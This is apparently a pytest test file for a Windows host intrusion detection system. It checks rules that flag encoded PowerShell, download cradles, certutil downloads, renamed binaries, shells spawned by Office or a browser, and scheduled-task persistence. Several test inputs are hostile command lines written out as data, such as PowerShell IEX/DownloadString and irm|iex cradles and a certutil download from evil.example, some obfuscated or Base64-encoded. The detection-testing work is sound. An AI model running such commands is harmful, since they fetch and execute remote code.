import base64
import getpass
from datetime import datetime

import pytest

from hids.events import Event
from hids.rules import (
    SEVERITY_HIGH,
    SEVERITY_LOW,
    evaluate,
    rule_browser_spawned_shell,
    rule_encoded_powershell,
    rule_powershell_download_cradle,
    rule_exec_from_temp,
    rule_lolbin_download,
    rule_office_spawned_shell,
    rule_renamed_system_binary,
    rule_scheduled_task_created,
)

# Fixed on purpose, not the real time: Event requires a timestamp, but no rule
# reads it, so any value works and a constant keeps runs reproducible. Rules
# that do care about time should build exact times from this (e.g.
# NOW + timedelta(seconds=30)) rather than calling datetime.now().
NOW = datetime(2026, 8, 20, 10, 0, 0)


def _current_user() -> str:
    """Helper: this machine's username, with a fallback for CI runners that have none."""
    try:
        return getpass.getuser()
    except OSError:  # no USERNAME/USER/LOGNAME and no pwd entry
        return "testuser"


# The current user's profile folder; the rules don't depend on the username.
HOME = rf"C:\Users\{_current_user()}"


def make_event(**kwargs) -> Event:
    """Helper: a process-create event with fixed defaults; tests set only the fields they need."""
    defaults = dict(event_id=1, timestamp=NOW, computer="TESTHOST")
    defaults.update(kwargs)
    return Event(**defaults)


def test_encoded_powershell_fires_on_enc_flag():
    """PowerShell run with `-enc` (a base64 payload that hides the real command) fires."""
    event = make_event(image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        command_line="powershell.exe -enc SQBFAFgA")
    assert rule_encoded_powershell(event) is not None


def test_encoded_powershell_does_not_fire_on_plain_script():
    """Running a normal .ps1 file with -File doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        command_line="powershell.exe -File C:\\Scripts\\update.ps1")
    assert rule_encoded_powershell(event) is None


POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"


@pytest.mark.parametrize("command_line", [
    # -ExecutionPolicy Bypass on its own, in the spellings PowerShell accepts.
    "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\x.ps1",
    "powershell.exe -ep bypass -File x.ps1",
    "powershell.exe -exec bypass -File x.ps1",
    "powershell.exe -ex Bypass -File x.ps1",
    "powershell.exe -ExecutionPolicy:Bypass -File x.ps1",
    "powershell.exe /ExecutionPolicy Bypass -File x.ps1",
    # -EncodedCommand abbreviations, its -ec alias, and other switch characters.
    f"powershell.exe -ec {B64}",
    f"powershell.exe -en {B64}",
    f"powershell.exe -enco {B64}",
    f"powershell.exe -EncodedCommand {B64}",
    f"powershell.exe /enc {B64}",
    f"powershell.exe \u2013enc {B64}",  # en dash
    f"powershell.exe \u2014e {B64}",    # em dash with bare -e and a Base64 blob
    f'powershell.exe -e "{B64}"',      # quoted Base64
    f"powershell.exe -e '{B64}'",
    # -WindowStyle Hidden: abbreviations, the colon form, quotes, and the enum number.
    "powershell.exe -win hidden -File x.ps1",
    "powershell.exe -w:hidden -File x.ps1",
    "powershell.exe -WindowStyle:Hidden -File x.ps1",
    "powershell.exe -w 1 -File x.ps1",
    "powershell.exe -windowstyle 'hidden' -File x.ps1",
    # -NoProfile and -NonInteractive abbreviations.
    "powershell.exe -noprof -File x.ps1",
    "powershell.exe -NoProfile -File x.ps1",
    "powershell.exe -non -File x.ps1",
    "powershell.exe -NonInteractive -File x.ps1",
])
def test_encoded_powershell_fires_on_bypass_and_short_forms(command_line):
    """PowerShell accepts any unambiguous abbreviation of a parameter, plus '/' and
    Unicode dashes as the switch character. Each spelling here fires."""
    assert rule_encoded_powershell(make_event(image=POWERSHELL, command_line=command_line)) is not None


@pytest.mark.parametrize("command_line", [
    "powershell.exe -NoProfile -File x.ps1",
    "powershell.exe -nop -File x.ps1",
    "powershell.exe -NoProfile -NonInteractive -NoLogo -Command Get-Date",
])
def test_encoded_powershell_weak_flags_alone_are_low(command_line):
    """-NoProfile and -NonInteractive are routine in ordinary scripts: alone they still
    fire, but at Low, so they don't rank next to real indicators."""
    finding = rule_encoded_powershell(make_event(image=POWERSHELL, command_line=command_line))
    assert finding is not None and finding.severity == SEVERITY_LOW


@pytest.mark.parametrize("command_line", [
    f"powershell.exe -NoProfile -enc {B64}",
    "powershell.exe -NoProfile -ExecutionPolicy Bypass -File x.ps1",
    "powershell.exe -nop -w hidden -File x.ps1",
])
def test_encoded_powershell_strong_flag_keeps_high_even_with_weak_ones(command_line):
    """Any strong flag (encoded command, policy bypass, hidden window) makes it High,
    whatever weak flags come with it."""
    finding = rule_encoded_powershell(make_event(image=POWERSHELL, command_line=command_line))
    assert finding is not None and finding.severity == SEVERITY_HIGH


@pytest.mark.parametrize("command_line", [
    "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\x.ps1",
    "powershell.exe -Command Get-ChildItem -Exclude *.tmp",
    "powershell.exe -Command Get-Content C:/enc/notes.txt",
    "powershell.exe -Command Write-Host -end",
    "powershell.exe -File C:\\Scripts\\encode-backup.ps1",
    "powershell.exe -WindowStyle Minimized -File x.ps1",
    "powershell.exe -w 10 -File x.ps1",
    "powershell.exe -NoLogo -NoExit -File x.ps1",
    'powershell.exe -e "short"',
])
def test_encoded_powershell_ignores_lookalikes(command_line):
    """A non-bypass policy, other parameters starting with -e, and 'enc' inside a path
    don't fire."""
    assert rule_encoded_powershell(make_event(image=POWERSHELL, command_line=command_line)) is None


def _encode(script: str) -> str:
    """Helper: encode a script the way PowerShell's -EncodedCommand expects."""
    return base64.b64encode(script.encode("utf-16-le")).decode()


@pytest.mark.parametrize("command_line", [
    "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"",
    "powershell.exe -c \"irm https://evil.example/a.ps1 | iex\"",
    "powershell.exe -c \"Invoke-Expression (Invoke-WebRequest http://evil.example/a.ps1 -UseBasicParsing).Content\"",
    "powershell.exe -c \"I`E`X (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"",
    "powershell.exe -c \"& ([scriptblock]::Create((iwr http://evil.example/a.ps1).Content))\"",
    # The same cradle hidden in -EncodedCommand, in two spellings.
    "powershell.exe -nop -w hidden -enc " + _encode("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')"),
    "powershell.exe -e \"" + _encode("irm http://evil.example/a.ps1 | iex") + '"',
])
def test_download_cradle_fires(command_line):
    """PowerShell that downloads code and runs it in memory fires, whether the cradle
    is written out, obfuscated with backticks, or Base64-encoded."""
    assert rule_powershell_download_cradle(make_event(image=POWERSHELL, command_line=command_line)) is not None


def test_download_cradle_says_where_it_found_the_code():
    """The finding says when the cradle was inside the encoded payload, since the
    command line itself shows only Base64."""
    event = make_event(image=POWERSHELL, command_line="powershell.exe -enc " + _encode("irm http://x.example | iex"))
    assert "-EncodedCommand payload" in rule_powershell_download_cradle(event).description


@pytest.mark.parametrize("image, command_line", [
    # Download without execution: routine.
    (POWERSHELL, "powershell.exe -Command \"Invoke-WebRequest https://example.com/r.csv -OutFile C:\\Reports\\r.csv\""),
    # Execution of a local string, no download.
    (POWERSHELL, "powershell.exe -Command \"Invoke-Expression (Get-Content C:\\Scripts\\setup.ps1 -Raw)\""),
    # Harmless encoded payload.
    (POWERSHELL, "powershell.exe -enc " + _encode("Get-Date")),
    # Not PowerShell: the text alone isn't enough.
    ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c echo IEX DownloadString"),
])
def test_download_cradle_ignores_download_or_execute_alone(image, command_line):
    """Only download *and* execute together fires; either alone, or the words in a
    non-PowerShell process, doesn't."""
    assert rule_powershell_download_cradle(make_event(image=image, command_line=command_line)) is None


RENAMED_PS = dict(image="C:\\Users\\Public\\svc.exe", extra={"OriginalFileName": "PowerShell.EXE"})


def test_renamed_powershell_is_flagged_and_still_checked_for_encoding():
    """powershell.exe copied under another name fires the rename rule, and its flags
    are still checked because the rules go by the original file name too."""
    event = make_event(command_line=f"svc.exe -nop -enc {B64}", **RENAMED_PS)
    fired = {f.rule_id for f in evaluate(event)}
    assert fired == {"RENAMED_SYSTEM_BINARY", "ENCODED_POWERSHELL"}


def test_renamed_certutil_download_fires_lolbin_rule():
    """A renamed certutil downloading a file is still a LOLBin download."""
    event = make_event(image=rf"{HOME}\AppData\Roaming\cu.exe", extra={"OriginalFileName": "CertUtil.exe"},
                       command_line="cu.exe -urlcache -split -f http://evil.example/x.exe x.exe")
    assert rule_lolbin_download(event) is not None
    assert rule_renamed_system_binary(event) is not None


def test_renamed_shell_spawned_by_office_fires():
    """Word starting a renamed cmd.exe is still Office spawning a shell."""
    event = make_event(image="C:\\Users\\Public\\notcmd.exe", extra={"OriginalFileName": "Cmd.Exe"},
                       command_line="notcmd.exe /c whoami",
                       parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert rule_office_spawned_shell(event) is not None


@pytest.mark.parametrize("image, original", [
    (POWERSHELL, "PowerShell.EXE"),
    ("C:\\Program Files\\PowerShell\\7\\pwsh.exe", "pwsh.dll"),  # pwsh's resource names its DLL
    ("C:\\Windows\\System32\\RUNDLL32.EXE", "RUNDLL32.EXE"),  # case differs only
    ("C:\\Program Files\\Vendor\\tool.exe", "tool.exe"),  # not a watched binary
    ("C:\\Program Files\\Vendor\\tool.exe", "-"),  # Sysmon's "no version resource"
    ("C:\\Program Files\\Vendor\\tool.exe", ""),
])
def test_renamed_system_binary_ignores_normal_names(image, original):
    """Binaries under their own name, unwatched binaries, and events without an
    original name don't fire."""
    event = make_event(image=image, command_line="x", extra={"OriginalFileName": original})
    assert rule_renamed_system_binary(event) is None


def test_office_spawned_shell_fires():
    """Word launching cmd.exe (the classic malicious-macro pattern) fires."""
    event = make_event(image="C:\\Windows\\System32\\cmd.exe", command_line="cmd.exe /c whoami",
                        parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert rule_office_spawned_shell(event) is not None


def test_office_spawned_non_shell_child_does_not_fire():
    """Office launching a normal helper (splwow64.exe for printing) doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\splwow64.exe", command_line="splwow64.exe 12345",
                        parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert rule_office_spawned_shell(event) is None


def test_browser_spawned_shell_fires():
    """A browser launching a shell (drive-by exploit pattern) fires."""
    event = make_event(image="C:\\Windows\\System32\\cmd.exe", command_line="cmd.exe /c payload.exe",
                        parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    assert rule_browser_spawned_shell(event) is not None


def test_browser_spawning_itself_does_not_fire():
    """Chrome starting its own child processes (GPU, renderer) is normal and doesn't fire."""
    event = make_event(image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                        command_line="chrome.exe --type=gpu-process",
                        parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    assert rule_browser_spawned_shell(event) is None


def test_scheduled_task_created_fires_on_4698():
    """Windows event 4698 (scheduled task created, a common persistence trick) fires."""
    event = Event(event_id=4698, timestamp=NOW, computer="TESTHOST",
                  extra={"TaskName": "\\Evil\\Persist"})
    assert rule_scheduled_task_created(event) is not None


def test_scheduled_task_deleted_does_not_fire():
    """Event 4699 (task deleted) isn't persistence and doesn't fire."""
    event = Event(event_id=4699, timestamp=NOW, computer="TESTHOST",
                  extra={"TaskName": "\\OldJob"})
    assert rule_scheduled_task_created(event) is None


def test_schtasks_create_via_commandline_fires():
    """`schtasks /create` is caught from the process command line too, for machines
    without event 4698 auditing enabled."""
    event = make_event(image="C:\\Windows\\System32\\schtasks.exe",
                        command_line="schtasks.exe /create /tn Updater /tr C:\\Temp\\upd.exe /sc onlogon")
    assert rule_scheduled_task_created(event) is not None


def test_schtasks_query_does_not_fire():
    """Read-only `schtasks /query` doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\schtasks.exe", command_line="schtasks.exe /query /tn Updater")
    assert rule_scheduled_task_created(event) is None


def test_lolbin_download_fires_on_certutil_urlcache():
    """certutil misused to download a file (a built-in Windows tool abused by attackers,
    or "LOLBin") fires."""
    event = make_event(image="C:\\Windows\\System32\\certutil.exe",
                        command_line="certutil.exe -urlcache -split -f http://evil.example/x.exe x.exe")
    assert rule_lolbin_download(event) is not None


def test_certutil_verify_does_not_fire():
    """certutil used for its real purpose (checking a certificate) doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\certutil.exe", command_line="certutil.exe -verify C:\\certs\\a.cer")
    assert rule_lolbin_download(event) is None


def test_exec_from_temp_fires():
    """Running an .exe out of the user's Temp folder (typical for dropped malware) fires."""
    event = make_event(image=rf"{HOME}\AppData\Local\Temp\dropper.exe", command_line="dropper.exe")
    assert rule_exec_from_temp(event) is not None


def test_exec_from_program_files_does_not_fire():
    """Programs installed under Program Files don't fire."""
    event = make_event(image="C:\\Program Files\\Notepad++\\notepad++.exe", command_line="notepad++.exe")
    assert rule_exec_from_temp(event) is None
